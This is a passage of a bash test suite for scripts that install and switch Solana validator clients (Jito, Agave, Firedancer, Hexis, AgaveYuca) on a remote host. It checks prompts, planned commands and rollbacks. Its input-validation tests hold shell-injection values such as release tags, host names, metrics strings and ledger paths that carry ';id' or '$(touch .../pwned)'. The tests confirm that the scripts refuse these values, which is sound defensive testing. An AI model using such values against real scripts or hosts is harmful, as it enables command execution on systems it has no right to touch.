  out="$(fsys "$WORK/mv-cc-jito.responses" vanilla "${st[@]}"; echo "rc=$?")"
  assert_not_contains "$out" "FAKE"
  assert_contains "$out" "'vanilla' needs the vanilla Firedancer binary you built: pass it after '--':  -- --fd-binary <path>"
  assert_contains "$out" "rc=1"
  it "given after '--' it is handed on"
  assert_contains "$(fsys "$WORK/mv-cc-jito.responses" vanilla "${st[@]}" -- --fd-binary "$WORK/binary")" \
    "FAKE reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --vanilla --fd-binary $WORK/binary"
  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/mv-cc-jito.responses" vanilla "${st[@]}" <<<"$WORK/nope
$WORK/binary")"
  it "at a terminal it is asked for, again when the path is not a file"
  assert_contains "$out" "No such file: $WORK/nope"
  assert_contains "$out" "FAKE reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --vanilla --fd-binary $WORK/binary"
  out="$(STUB_RESPONSES=$WORK/mv-cc-jito.responses system "${st[@]}" --print)"
  it "the hexis goal there is one move: the Hexis Agave client goes in behind Firedancer, which is then left for it"
  assert_contains "$out" "hexis       Move from Firedancer to the Hexis Agave client v5.0.0+concorde.1: installs it behind Firedancer, then stops Firedancer and starts it"
  it "installing it restarts nothing, since Firedancer is what runs"
  assert_contains "$out" "runs: ./ascend.sh migrate --host 1.2.3.4 --ssh-key $WORK/key --hexis-tag 'v5.0.0+concorde.1'"
  assert_not_contains "$(grep 'ascend.sh migrate' <<<"$out")" "--restart"
  assert_contains "$out" "then: ./reawaken.sh rollback --host 1.2.3.4 --ssh-key $WORK/key"
  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/mv-cc-jito.responses" hexis "${st[@]}" <<<"$WORK/signer.json")"
  it "run, it asks for the signer and goes from one script to the other"
  assert_order "$out" "FAKE ascend.sh migrate --host 1.2.3.4 --ssh-key $WORK/key --hexis-tag v5.0.0+concorde.1 --hexis-signer $WORK/signer.json" \
    "FAKE reawaken.sh rollback --host 1.2.3.4 --ssh-key $WORK/key"
  out="$(FAKE_FAIL_MODE=migrate FAKE_RC=5 fsys "$WORK/mv-cc-jito.responses" hexis "${st[@]}"; echo "rc=$?")"
  it "when the install fails, Firedancer is not left"
  assert_not_contains "$out" "FAKE reawaken.sh rollback"
  assert_contains "$out" "rc=5"
  out="$(FAKE_FAIL_MODE=rollback FAKE_RC=6 fsys "$WORK/mv-cc-jito.responses" hexis "${st[@]}"; echo "rc=$?")"
  it "when the switch fails, the move is said to be half done"
  assert_contains "$out" "'hexis' is half done (exit 6)"
  assert_contains "$out" "rc=6"
  it "a dry run of it is a dry run of both halves"
  assert_contains "$(fsys "$WORK/mv-cc-jito.responses" hexis "${st[@]}" -- --dry-run)" "FAKE reawaken.sh rollback --host 1.2.3.4 --ssh-key $WORK/key --dry-run"

  st_host "$WORK/mv-cc-hexis.responses" "$FD_CC" "$S_HEXIS"
  it "with the Hexis Agave client behind Firedancer, the hexis goal goes back to it"
  assert_contains "$(STUB_RESPONSES=$WORK/mv-cc-hexis.responses system hexis "${st[@]}" --print)" "Would run: ./reawaken.sh rollback --host 1.2.3.4 --ssh-key $WORK/key"

  it "a vanilla host with no arb signer is asked for one on the way to the Concorde"
  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/st-upfd.responses" firedancer "${st[@]}" <<<"$WORK/signer.json")"
  assert_contains "$out" "The Concorde signs its arb with a keypair"
  assert_contains "$out" "FAKE reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --fd-tag v26.2.0+concorde.1 --hexis-signer $WORK/signer.json"
  st_host "$WORK/mv-os-signer.responses" "$FD_OS\nfd_signer=yes" "$S_JITO"
  it "and is not asked when one was left on the host"
  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/mv-os-signer.responses" firedancer "${st[@]}" <<<"")"
  assert_not_contains "$out" "signs its arb"
  assert_contains "$out" "FAKE reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --fd-tag v26.2.0+concorde.1"

  # Staged, not running: the goal has to match what is staged
  st_host "$WORK/mv-staged-os.responses" 'agave_active=active\nfd_enabled=disabled\nfd_release=v26.11.0\nfd_config=yes\nfd_arb=no' "$S_JITO"
  out="$(STUB_RESPONSES=$WORK/mv-staged-os.responses system "${st[@]}" --print)"
  it "with vanilla Firedancer staged, the vanilla goal is the cutover"
  assert_contains "$out" "vanilla     Move to vanilla Firedancer, step 2 of 2: stop Jito and start v26.11.0"
  it "and the firedancer goal stages the Concorde instead of cutting over to the wrong one"
  assert_contains "$out" "runs: ./reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --fd-tag 'v26.2.0+concorde.1'"
  it "with the Concorde staged, the vanilla goal stages vanilla Firedancer"
  assert_contains "$(STUB_RESPONSES=$WORK/st-staged.responses system vanilla "${st[@]}" --print)" \
    "Would run: ./reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --vanilla --fd-binary <path>"

  # A plain Agave validator.sh names no Block Engine
  st_host "$WORK/mv-agave.responses" 'agave_active=active\nfd_enabled=disabled\nfd_release=\nfd_config=no' "$S_MAIN"
  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/mv-agave.responses" vanilla "${st[@]}" <<<"$WORK/binary
not a url
https://ams.mainnet.block-engine.jito.wtf
lots
700
n")"
  it "from plain Agave, the first Firedancer config is asked which Block Engine to use"
  assert_contains "$out" "plain Agave takes no Jito bundles, so validator.sh names no Block Engine for Firedancer to use."
  assert_contains "$out" "Not a URL: not a url"
  it "and what the Jito tip commission is"
  assert_contains "$out" "A number, e.g. 500"
  assert_contains "$out" "FAKE reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --vanilla --fd-binary $WORK/binary --block-engine-url https://ams.mainnet.block-engine.jito.wtf --commission-bps 700"
  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/mv-agave.responses" vanilla "${st[@]}" <<<"$WORK/binary
")"
  it "Enter there is no bundles"
  assert_contains "$out" "--fd-binary $WORK/binary --no-block-engine"
  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/mv-agave.responses" vanilla "${st[@]}" <<<"$WORK/binary
https://ams.mainnet.block-engine.jito.wtf")"
  it "a commission that is never given ends the move instead of asking for ever"
  assert_contains "$out" "Nothing was changed."
  assert_not_contains "$out" "FAKE"

  # Jito and plain Agave are arise.sh's: run from here with the flags it recorded
  REC='*head -n 100 /home/sol/.arise-flags*|# recorded 2026-11-28 14:03 CST\n--vote-account VoTe111\n--network mainnet\n--client jito\n--client-version v4.4.1-jito\n--client-repo https://github.com/jito-foundation/jito-solana.git\n--commission-bps 500\n--hexis\n--hexis-tag v5.0.0+concorde.1\n--poh-pinned-core 4'
  mv_rec() { st_host "$1" "$2" "$3"; printf '%s\n' "$REC" '*cp -p /home/sol/validator.sh*|copied' >> "$1"; }
  mv_rec "$WORK/mv-rec-jito.responses" 'agave_active=active\nfd_enabled=disabled\nfd_release=\nfd_config=no' "$S_JITO"
  ARISE_AGAVE="FAKE arise.sh --host 1.2.3.4 --ssh-key $WORK/key --vote-account VoTe111 --network mainnet --commission-bps 500 --poh-pinned-core 4 --client agave --restart --identity $WORK/id.json"

  out="$(STUB_RESPONSES=$WORK/mv-rec-jito.responses system "${st[@]}" --print)"
  it "with its flags recorded, a Jito host is offered plain Agave"
  assert_contains "$out" "agave       Move from Jito to plain Agave: arise.sh builds it on the host, rewrites validator.sh and restarts at a safe window"
  it "the command drops the old client, its version and repo, and anything of Hexis's"
  assert_contains "$out" "runs: ./arise.sh --host 1.2.3.4 --ssh-key $WORK/key --vote-account VoTe111 --network mainnet --commission-bps 500 --poh-pinned-core 4 --client agave --restart --identity <staked_identity.json>"
  it "and a newer Jito, keeping the repo it is built from"
  assert_contains "$out" "upgrade     Upgrade Jito: arise.sh builds the release you pick on the host and restarts onto it at a safe window"
  assert_contains "$out" "--client-repo https://github.com/jito-foundation/jito-solana.git --commission-bps 500 --poh-pinned-core 4 --client jito --restart --identity <staked_identity.json>"

  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/mv-rec-jito.responses" agave "${st[@]}" <<<"$WORK/id.json
y")"
  it "the agave goal asks for your identity file"
  assert_contains "$out" "arise.sh checks the identity on the host against yours before it changes anything."
  it "says what arise.sh is about to do, and asks before it does"
  assert_order "$out" "It restarts the validator when a window with no leader slot comes, without asking again." "Running: ./arise.sh"
  it "and on yes runs arise.sh with the recorded flags and the new client"
  assert_contains "$out" "$ARISE_AGAVE"
  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/mv-rec-jito.responses" agave "${st[@]}" <<<"$WORK/id.json
n")"
  it "anything but yes runs nothing"
  assert_contains "$out" "Nothing was changed."
  assert_not_contains "$out" "FAKE"
  out="$(fsys "$WORK/mv-rec-jito.responses" agave "${st[@]}"; echo "rc=$?")"
  it "with nobody to ask, the identity has to come after '--'"
  assert_contains "$out" "'agave' needs your staked_identity.json: pass it after '--':  -- --identity <path>"
  assert_not_contains "$out" "FAKE"
  out="$(fsys "$WORK/mv-rec-jito.responses" agave "${st[@]}" -- --identity "$WORK/id.json"; echo "rc=$?")"
  it "with nobody there to read them, flags read back from the host are shown and not run"
  assert_contains "$out" "Flags read back from the host are only run with you there to check them"
  assert_contains "$out" "  ./arise.sh --host 1.2.3.4 --ssh-key $WORK/key"
  assert_not_contains "$out" "FAKE"
  assert_contains "$out" "rc=1"
  it "at a terminal the operator is told that the validator user can edit that record"
  assert_order "$(HEXIS_ASSUME_TTY=1 fsys "$WORK/mv-rec-jito.responses" agave "${st[@]}" -- --identity "$WORK/id.json" <<<"y")" \
    "The validator user can edit that record" "$ARISE_AGAVE"
  it "--tag names the release to build"
  assert_contains "$(HEXIS_ASSUME_TTY=1 fsys "$WORK/mv-rec-jito.responses" upgrade "${st[@]}" --tag v4.4.2-jito -- --identity "$WORK/id.json" <<<"y")" \
    "--client jito --client-version v4.4.2-jito --restart --identity $WORK/id.json"
  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/mv-rec-jito.responses" agave "${st[@]}" -- --identity "$WORK/id.json" <<<"y")"
  it "arise.sh keeps no copy of the validator.sh it replaces, so one is made first"
  assert_contains "$out" "The validator.sh there now is kept as /home/sol/validator.sh.before-arise."
  grep -v 'cp -p' "$WORK/mv-rec-jito.responses" > "$WORK/mv-rec-nocopy.responses"
  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/mv-rec-nocopy.responses" agave "${st[@]}" -- --identity "$WORK/id.json" <<<"y"; echo "rc=$?")"
  it "and arise.sh is not run when the copy could not be made"
  assert_contains "$out" "not running arise.sh without one"
  assert_not_contains "$out" "FAKE"
  assert_contains "$out" "rc=1"

  # Nothing recorded: the flags are read back from the validator.sh on the host
  S_FULL="${S_MAIN}    --vote-account 7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2 ${SL}    --commission-bps 800 ${SL}    --xdp-cpu-cores 2 ${SL}    --poh-pinned-cpu-core 12 ${SL}    --xdp-interface enp1s0 ${SL}    --xdp-zero-copy ${SL}"
  st_host "$WORK/mv-guess-fd.responses" "$FD_CC" "${S_JITO}${S_FULL}"
  printf '%s\n' '*cp -p /home/sol/validator.sh*|copied' >> "$WORK/mv-guess-fd.responses"
  GUESSED="--vote-account 7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2 --network mainnet --commission-bps 800 --xdp-cpu-cores 2 --poh-pinned-core 12 --xdp-interface enp1s0 --xdp-zero-copy on --no-auto-disks --no-perch --client agave --restart"
  out="$(STUB_RESPONSES=$WORK/mv-guess-fd.responses system "${st[@]}" --print)"
  it "from Hexis Firedancer with Jito behind it, plain Agave is offered even where arise.sh recorded nothing"
  assert_contains "$out" "agave       Move from Firedancer to plain Agave: arise.sh installs it beside Firedancer, then Firedancer is stopped and it is started"
  it "with its flags read back from validator.sh: vote account, cluster, commission and XDP, disks and perch left alone"
  assert_contains "$out" "runs: ./arise.sh --host 1.2.3.4 --ssh-key $WORK/key ${GUESSED} --identity <staked_identity.json>"
  it "and says that they were worked out, not recorded"
  assert_contains "$out" "these were worked out from validator.sh there. Check them before you run it"
  it "so from Hexis Firedancer all three Agave-family clients can be chosen"
  assert_contains "$out" "jito        Go back from Firedancer to Jito"
  assert_contains "$out" "hexis       Move from Firedancer to the Hexis Agave client"
  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/mv-guess-fd.responses" agave "${st[@]}" <<<"$WORK/id.json
y")"
  it "run at a terminal, it says what arise.sh changes besides the client before it asks"
  assert_order "$out" "it applies its own users, SSH hardening and firewall rules" "FAKE arise.sh --host 1.2.3.4 --ssh-key $WORK/key ${GUESSED} --identity $WORK/id.json"
  out="$(fsys "$WORK/mv-guess-fd.responses" agave "${st[@]}" -- --identity "$WORK/id.json"; echo "rc=$?")"
  it "with nobody there to check them, flags that were worked out are not run"
  assert_contains "$out" "only run with you there to check them"
  assert_not_contains "$out" "FAKE"
  assert_contains "$out" "rc=1"
  st_host "$WORK/mv-guess-noxdp.responses" 'agave_active=active\nfd_enabled=disabled\nfd_release=\nfd_config=no' "${S_JITO}${S_MAIN}    --vote-account 7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2 ${SL}"
  it "a validator.sh with no XDP flags is kept without XDP"
  assert_contains "$(STUB_RESPONSES=$WORK/mv-guess-noxdp.responses system agave "${st[@]}" --print)" "--network mainnet --no-xdp --no-auto-disks --no-perch --client agave"
  sed 's|--ledger /mnt/ledger|--ledger /data/ledger|' "$WORK/mv-guess-noxdp.responses" > "$WORK/mv-guess-ledger.responses"
  it "a ledger where arise.sh would not put it is not handed to arise.sh"
  out="$(STUB_RESPONSES=$WORK/mv-guess-ledger.responses system agave "${st[@]}" || true)"
  assert_contains "$out" "could not be worked out from validator.sh"
  assert_not_contains "$out" "Running:"

  it "the jito goal has nothing to do on a Jito host"
  assert_contains "$(STUB_RESPONSES=$WORK/mv-rec-jito.responses system jito "${st[@]}")" "Nothing to do for 'jito': sol@1.2.3.4 already runs Jito"

  mv_rec "$WORK/mv-rec-hexis.responses" 'agave_active=active\nfd_enabled=disabled\nfd_release=\nfd_config=no\nagave_release=v4.0.0+concorde.1' "$S_HEXIS"
  it "leaving the Hexis Agave client for Jito is the jito goal"
  assert_contains "$(STUB_RESPONSES=$WORK/mv-rec-hexis.responses system "${st[@]}" --print)" \
    "jito        Move from Hexis Agave to Jito: arise.sh builds it on the host, rewrites validator.sh and restarts at a safe window"

  mv_rec "$WORK/mv-rec-fd.responses" "$FD_CC" "$S_JITO"
  out="$(STUB_RESPONSES=$WORK/mv-rec-fd.responses system "${st[@]}" --print)"
  it "from Firedancer with Jito behind it, plain Agave is installed beside Firedancer and switched to"
  assert_contains "$out" "agave       Move from Firedancer to plain Agave: arise.sh installs it beside Firedancer, then Firedancer is stopped and it is started"
  it "while Jito, which is already there, is only the way back"
  assert_contains "$out" "jito        Go back from Firedancer to Jito"

  it "a validator user that is not sol is not handed to arise.sh, which knows no other"
  sed 's|/home/sol|/home/validator|g' "$WORK/mv-rec-jito.responses" > "$WORK/mv-rec-user.responses"
  out="$(STUB_RESPONSES=$WORK/mv-rec-user.responses system agave "${st[@]}" --user validator || true)"
  assert_contains "$out" "'agave' does not apply to validator@1.2.3.4: arise.sh does this, and it only knows the validator user 'sol'"

  it "arise_flags_for leaves the flags of a client that is staying alone, apart from its version"
  assert_eq "$(arise_flags_for "--network mainnet --client agave --client-version v4.4.1 --client-repo https://example.com/a.git --no-xdp" agave v4.4.2)" \
    "--network mainnet --client-repo https://example.com/a.git --no-xdp --client agave --client-version v4.4.2"
  it "and drops Firedancer's when the host leaves it"
  assert_eq "$(arise_flags_for "--client firedancer --fd-tag v26.2.0+concorde.1 --fd-vanilla --network mainnet --build-client" jito)" "--network mainnet --client jito"

  it "a release whose tag carries shell syntax is not put into a command"
  out="$(STUB_RELEASES="v9';touch $WORK/pwned;'|agave-validator-linux-amd64" STUB_RESPONSES=$WORK/st-hexis.responses system upgrade "${st[@]}" -- --dry-run; echo "rc=$?")"
  assert_contains "$out" "Ignoring a release whose tag has unexpected characters"
  assert_contains "$out" "rc=1"
  assert_file_missing "$WORK/pwned"

  it "--tag is checked the same way"
  assert_contains "$(STUB_RESPONSES=$WORK/st-hexis.responses system upgrade "${st[@]}" --tag "v1';id;'" --print)" "--tag is not a valid release tag"

  it "a host name with shell syntax is refused before anything connects"
  assert_contains "$(system --host '1.2.3.4;id' --ssh-key "$WORK/key")" "--host is not a hostname or IP"

  it "a key path with a space reaches the next script as one argument"
  cp "$WORK/key" "$WORK/my key"
  assert_contains "$(STUB_RESPONSES=$WORK/st-hexis.responses system upgrade --host 1.2.3.4 --ssh-key "$WORK/my key" --print)" "--ssh-key $WORK/my\\ key"
  unset STUB_RELEASES
fi

# === values that end up in files and commands on the host ====================
if should_run "hardening"; then
group "values checked before they reach the host"
  source "${ROOT}/lib/hexis.sh"
  source "${ROOT}/lib/firedancer.sh"
  hd=("${arise_base[@]}" --ssh-key "$WORK/key" --identity "$WORK/id.json")
  HT=$(printf '\t')

  it "a metrics string that would run a command from validator.sh is refused"
  assert_contains "$(arise "${hd[@]}" --metrics-config 'host=h,db=d,u=u,p=x$(id)')" "--metrics-config contains a character that cannot go into validator.sh"

  it "so is an arb metrics string that would close its quotes"
  assert_contains "$(arise "${hd[@]}" --hexis --hexis-binary "$WORK/binary" --hexis-metrics-config 'host=h,db=d,u=u,p=a"b')" "The arb metrics string contains a character"

  it "an ordinary metrics string is accepted"
  assert_not_contains "$(arise "${hd[@]}" --metrics-config 'host=https://m.example:8086,db=d,u=u_w,p=Pa-ss_1')" "cannot go into validator.sh"

  it "a Hexis address that is not base58 is refused"
  assert_contains "$(arise "${hd[@]}" --hexis --hexis-binary "$WORK/binary" --hexis-okx-token-ledger 'x; id')" "--hexis-okx-token-ledger: not a base58 address"
  assert_contains "$(arise "${hd[@]}" --hexis --hexis-binary "$WORK/binary" --hexis-profit-wallet 'FevX9jr7HQ43anpFpUA88M8eA1Xk22fLVqPG6YEERr4O')" "--hexis-profit-wallet: not a base58 address"
  assert_contains "$(arise "${hd[@]}" --hexis --hexis-binary "$WORK/binary" --hexis-base-mints 'So11111111111111111111111111111111111111112,nope')" "--hexis-base-mints: not a base58 address: nope"

  it "the Control port cannot be opened to every address"
  assert_contains "$(arise "${hd[@]}" --hexis --hexis-binary "$WORK/binary" --hexis-control-allow 0.0.0.0/0)" "--hexis-control-allow must be one IP or a CIDR narrower than /0"

  it "a Hexis release tag with a + in it is a valid tag"
  assert_not_contains "$(arise "${hd[@]}" --hexis --hexis-tag 'v4.2.1+concorde.3')" "is not a valid tag"
  assert_not_contains "$(arise "${hd[@]}" --client firedancer --fd-tag 'v26.10.8+concorde.4' --concorde-tables "$ROOT/test/fixtures/concorde-tables.toml")" "is not a valid tag"

  it "a tag that starts with a dash is not"
  assert_contains "$(arise "${hd[@]}" --hexis --hexis-tag '--repo')" "--hexis-tag is not a valid tag"
  assert_contains "$(arise "${hd[@]}" --hexis --hexis-binary "$WORK/binary" --hexis-setup-tag '-x')" "--hexis-setup-tag is not a valid tag"

  it "ascend.sh checks its paths, names and tags"
  assert_contains "$(ascend upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --hexis-binary "$WORK/binary" --hexis-dir '/home/sol/hexis; id')" "--hexis-dir must be an absolute path without spaces"
  assert_contains "$(ascend upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --hexis-binary "$WORK/binary" --user 'sol;id')" "--user is not a valid user name"
  assert_contains "$(ascend promote --host 1.2.3.4 --ssh-key "$WORK/key" --release 'v1;id')" "--release is not a valid release name"
  assert_contains "$(ascend migrate --host 1.2.3.4 --ssh-key "$WORK/key" --hexis-binary "$WORK/binary" --hexis-profit-wallet 'not-a-wallet')" "--hexis-profit-wallet: not a base58 address"

  it "reawaken.sh checks its paths, names and tags"
  rw() { ( cd "$ROOT" && ./reawaken.sh "$@" ) 2>&1; }
  assert_contains "$(rw status --host 1.2.3.4 --ssh-key "$WORK/key" --fd-dir '/home/sol/fd $(id)')" "--fd-dir must be an absolute path without spaces"
  assert_contains "$(rw status --host 1.2.3.4 --ssh-key "$WORK/key" --agave-service 'sol;id')" "--agave-service is not a valid unit name"
  assert_contains "$(rw stage --host 1.2.3.4 --ssh-key "$WORK/key" --fd-tag 'v1;id')" "--fd-tag is not a valid tag"
  assert_contains "$(rw cutover --host 1.2.3.4 --ssh-key "$WORK/key" --min-idle-time soon)" "--min-idle-time must be a number of minutes"

  it "a value read from validator.sh that carries shell syntax is dropped, with a warning"
  vsh="exec agave-validator \\
    --ledger /x\$(touch${HT}/tmp/pwned) \\
    --identity \"/home/sol/identity.json\" \\
    --block-engine-url https://ny.mainnet.block-engine.jito.wtf"
  out="$(fd_vsh_flag "$vsh" "--ledger" 2>&1)"
  assert_contains "$out" "Ignoring --ledger in validator.sh: it is not a plain value"
  assert_not_contains "$out" "touch"

  it "a quoted path loses its quotes and a URL comes through whole"
  assert_eq "$(fd_vsh_flag "$vsh" "--identity")" "/home/sol/identity.json"
  assert_eq "$(fd_vsh_flag "$vsh" "--block-engine-url")" "https://ny.mainnet.block-engine.jito.wtf"

  it "the same goes for a value read from a TOML file on the host"
  out="$(fd_toml_get 'base = "/mnt/ledger/fd$(id)"' base 2>&1)"
  assert_contains "$out" "it is not a plain value"
  assert_eq "$(fd_toml_get 'base = "/mnt/ledger/firedancer"' base)" "/mnt/ledger/firedancer"

  it "root does not change the owner of a path inside the validator user's own directories"
  out="$(arise "${hd[@]}")"
  assert_contains "$out" 'runuser -u "$SOL_USER" -- mkdir -p "$dir"'
  assert_contains "$out" "ExecStart=/usr/local/sbin/sol-fix-mounts"
  assert_not_contains "$out" "ExecStart=/bin/chown"

  it "the boot-time ownership fix leaves alone what the validator user could have swapped"
  # Run the generated helper against a scratch tree, with stat and chown stood
  # in for: the mount point's parent is root's, everything under it is sol's.
  fx="$WORK/fixmounts"; mkdir -p "$fx/bin" "$fx/mnt/ledger/snapshots" "$fx/home/logs"
  printf '%s\n' '#!/bin/sh' 'case "$3" in */mnt) echo root ;; *) echo sol ;; esac' > "$fx/bin/stat"
  printf '%s\n' '#!/bin/sh' 'shift; echo "$@" >> "'"$fx"'/chowned"' > "$fx/bin/chown"
  chmod +x "$fx/bin/stat" "$fx/bin/chown"
  sed -n '/^cat > \/usr\/local\/sbin\/sol-fix-mounts <<FIXEOF$/,/^FIXEOF$/p' "$ROOT/arise.sh" | sed '1d;$d' > "$fx/template"
  # shellcheck disable=SC2034  # read by the eval'd template below
  ( LEDGER_PATH="$fx/mnt/ledger" SNAPSHOTS_PATH="$fx/mnt/ledger/snapshots" ACCOUNTS_PATH="$fx/mnt/ledger" SOL_HOME="$fx/home" SOL_USER=sol
    eval "cat <<FIXEOF
$(cat "$fx/template")
FIXEOF" ) > "$fx/sol-fix-mounts"
  ( PATH="$fx/bin:$PATH" sh "$fx/sol-fix-mounts" ); rc=$?
  assert_eq "$rc" "0"
  assert_contains "$(cat "$fx/chowned")" "$fx/mnt/ledger"
  assert_not_contains "$(cat "$fx/chowned")" "snapshots"
  assert_not_contains "$(cat "$fx/chowned")" "logs"

  it "and still stops the validator from starting when a data directory is missing"
  rmdir "$fx/home/logs"
  ( PATH="$fx/bin:$PATH" sh "$fx/sol-fix-mounts" ) >/dev/null 2>&1; rc=$?
  assert_eq "$rc" "1"
fi

# === arise.sh on a host that already runs a validator =======================
# These run arise.sh for real (not --dry-run) against the stub ssh, which
# answers the host-state probes and records every script and file sent.
if should_run "switch"; then
group "client switch (arise.sh on a live host)"
  PK=7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2
  JITO_REPO=https://github.com/jito-foundation/jito-solana.git
  AGAVE_REPO=https://github.com/anza-xyz/agave.git
  ID_SUM="$(shasum -a 256 "$WORK/id.json" | cut -d' ' -f1)"
  EXE=/home/sol/.local/share/solana/install/releases/v4.4.1-jito/bin/agave-validator
  sw_base=(--host 1.2.3.4 --vote-account "$PK" --network mainnet --commission-bps 0
           --jito-region frankfurt --no-auto-disks --no-xdp --no-perch
           --ssh-key "$WORK/key" --identity "$WORK/id.json")

  # sw_run <name> <state: agave_active fd_active fd_enabled client exe> <build line> <extra ssh responses> <args...>
  # Leaves the output in $out, scripts and written files in $WORK/<name>.scripts
  # and every ssh command line in $WORK/<name>.ssh.
  sw_run() {
    local name="$1" state="$2" build="$3" extra="$4"; shift 4
    local a b c d e
    read -r a b c d e <<<"$state"
    {
      printf '%s\n' "*fd_enabled*|STATE|agave_active|$a\\nSTATE|fd_active|$b\\nSTATE|fd_enabled|$c\\nSTATE|client|$d\\nSTATE|exe|${e:-}"
      printf '%s\n' "*.arise-build*cut*|$build"
      printf '%s\n' '*PROBE_DONE*|PROBE_DONE'
    } > "$WORK/$name.script-responses"
    {
      printf '%s\n' "*sha256sum*|$ID_SUM"
      [[ -n "$extra" ]] && printf '%b\n' "$extra"
      printf '%s\n' '*echo ok*|ok'
    } > "$WORK/$name.responses"
    : > "$WORK/$name.scripts"; : > "$WORK/$name.ssh"
    out="$(STUB_RESPONSES="$WORK/$name.responses" STUB_SCRIPT_RESPONSES="$WORK/$name.script-responses" \
           STUB_SCRIPT_LOG="$WORK/$name.scripts" STUB_LOG="$WORK/$name.ssh" SUDO_PASS=pw \
           START_POLL_SECONDS=0 START_SETTLE_SECONDS=0 REBOOT_POLL_SECONDS=0 \
           arise "${sw_base[@]}" "$@" </dev/null; echo "rc=$?")"
  }
  # The validator.sh that was written, from the recorded files
  sw_vsh() { awk '/^### /{f=0} /^### .*validator\.sh\.arise-tmp/{f=1; next} f' "$WORK/$1.scripts"; }

  # --- a new server ---
  sw_run fresh "inactive inactive not-found none" "BUILD|NONE|" "" --client-version v4.4.1-jito

  it "a new server is installed from scratch"
  assert_contains "$out" "No validator on this host yet"

  it "the client is built there"
  assert_contains "$(cat "$WORK/fresh.scripts")" "CLIENT_REPO=$JITO_REPO"

  it "sol.service is enabled"
  assert_contains "$(cat "$WORK/fresh.scripts")" "HOLD_SOL=false"

  it "the build uses the flags that replaced --validator-only where the release has them"
  assert_contains "$(cat "$WORK/fresh.scripts")" "if grep -q -- '--no-build-dev-bins' scripts/cargo-install-all.sh; then"
  assert_contains "$(cat "$WORK/fresh.scripts")" 'scripts/cargo-install-all.sh --no-build-dev-bins --no-build-deprecated-bins "$TARGET"'
  assert_contains "$(cat "$WORK/fresh.scripts")" 'scripts/cargo-install-all.sh --validator-only "$TARGET"'

  it "a real AgaveYuca install downloads the public release, checks it, and links it in"
  sw_run yuca-new "inactive inactive not-found none" "BUILD|NONE|" \
    '*agave-validator.incoming --version*|agave-validator 4.5.0 (src:cd525e9; feat:1, client:AgaveYuca)\n*solana-keygen pubkey /home/sol/staked*|7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2\n*test -x /home/sol/yuca/agave-validator*|@fail' \
    --yuca --yuca-tag 'v4.5.0-jito+agaveyuca.1' --yuca-builders a.test:18200,b.test:18200
  assert_contains "$out" "rc=0"
  assert_contains "$out" "Checksum OK: agave-validator-linux-amd64"
  assert_contains "$out" "AgaveYuca validator: v4.5.0-jito+agaveyuca.1 (4.5.0)"
  assert_contains "$(cat "$WORK/yuca-new.ssh")" "https://github.com/yuca-gg/agaveyuca/releases/download/v4.5.0-jito%2Bagaveyuca.1/agaveyuca_4.5.0-jito%2Bagaveyuca.1_checksums.txt"
  assert_contains "$(cat "$WORK/yuca-new.scripts")" "YUCA_RELEASE=v4.5.0-jito+agaveyuca.1"
  assert_contains "$(sw_vsh yuca-new)" "PATH=/home/sol/yuca:"
  assert_contains "$(sw_vsh yuca-new)" "--yuca-builders a.test:18200,b.test:18200"
  assert_not_contains "$(sw_vsh yuca-new)" "--bam-url"
  assert_not_contains "$(cat "$WORK/yuca-new.scripts")" "cargo-install-all.sh --"
  it "it says what the Yuca team has to list"
  assert_contains "$out" "validator identity   7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2"
  assert_contains "$out" "public IPv4          1.2.3.4"
  it "the builders are recorded with the host's flags, the binary's path is not"
  assert_contains "$(cat "$WORK/yuca-new.scripts")" "--yuca-builders a.test:18200,b.test:18200"

  it "a binary that does not say it is AgaveYuca is not installed"
  sw_run yuca-wrong "inactive inactive not-found none" "BUILD|NONE|" \
    '*agave-validator.incoming --version*|agave-validator 4.5.0 (src:abc; feat:1, client:JitoLabs)' \
    --yuca --yuca-binary "$WORK/binary" --yuca-builders a.test:18200
  assert_contains "$out" "does not say it is AgaveYuca"
  assert_contains "$out" "rc=1"

  it "with no release named, the newest is taken"
  STUB_YUCA_LATEST='v4.5.0-jito+agaveyuca.2' sw_run yuca-latest "inactive inactive not-found none" "BUILD|NONE|" \
    '*agave-validator.incoming --version*|agave-validator 4.5.0 (src:cd525e9; feat:1, client:AgaveYuca)\n*test -x /home/sol/yuca/agave-validator*|@fail' \
    --yuca --yuca-builders a.test:18200
  assert_contains "$out" "Newest AgaveYuca release: v4.5.0-jito+agaveyuca.2"
  assert_contains "$out" "rc=0"

  it "a host that already runs AgaveYuca is recognised as that"
  sw_run yuca-live "active inactive not-found yuca /home/sol/yuca/releases/v4.5.0-jito+agaveyuca.1/agave-validator" "BUILD|NONE|" "" \
    --yuca --yuca-builders a.test:18200
  assert_contains "$out" "This host runs AgaveYuca (Jito with the Yuca client) today"

  it "nothing is restarted on a new server, even with --restart"
  sw_run fresh-r "inactive inactive not-found none" "BUILD|NONE|" "" --client-version v4.4.1-jito --restart
  assert_contains "$out" "no validator was running on this host"
  assert_not_contains "$(cat "$WORK/fresh-r.ssh")" " exit "

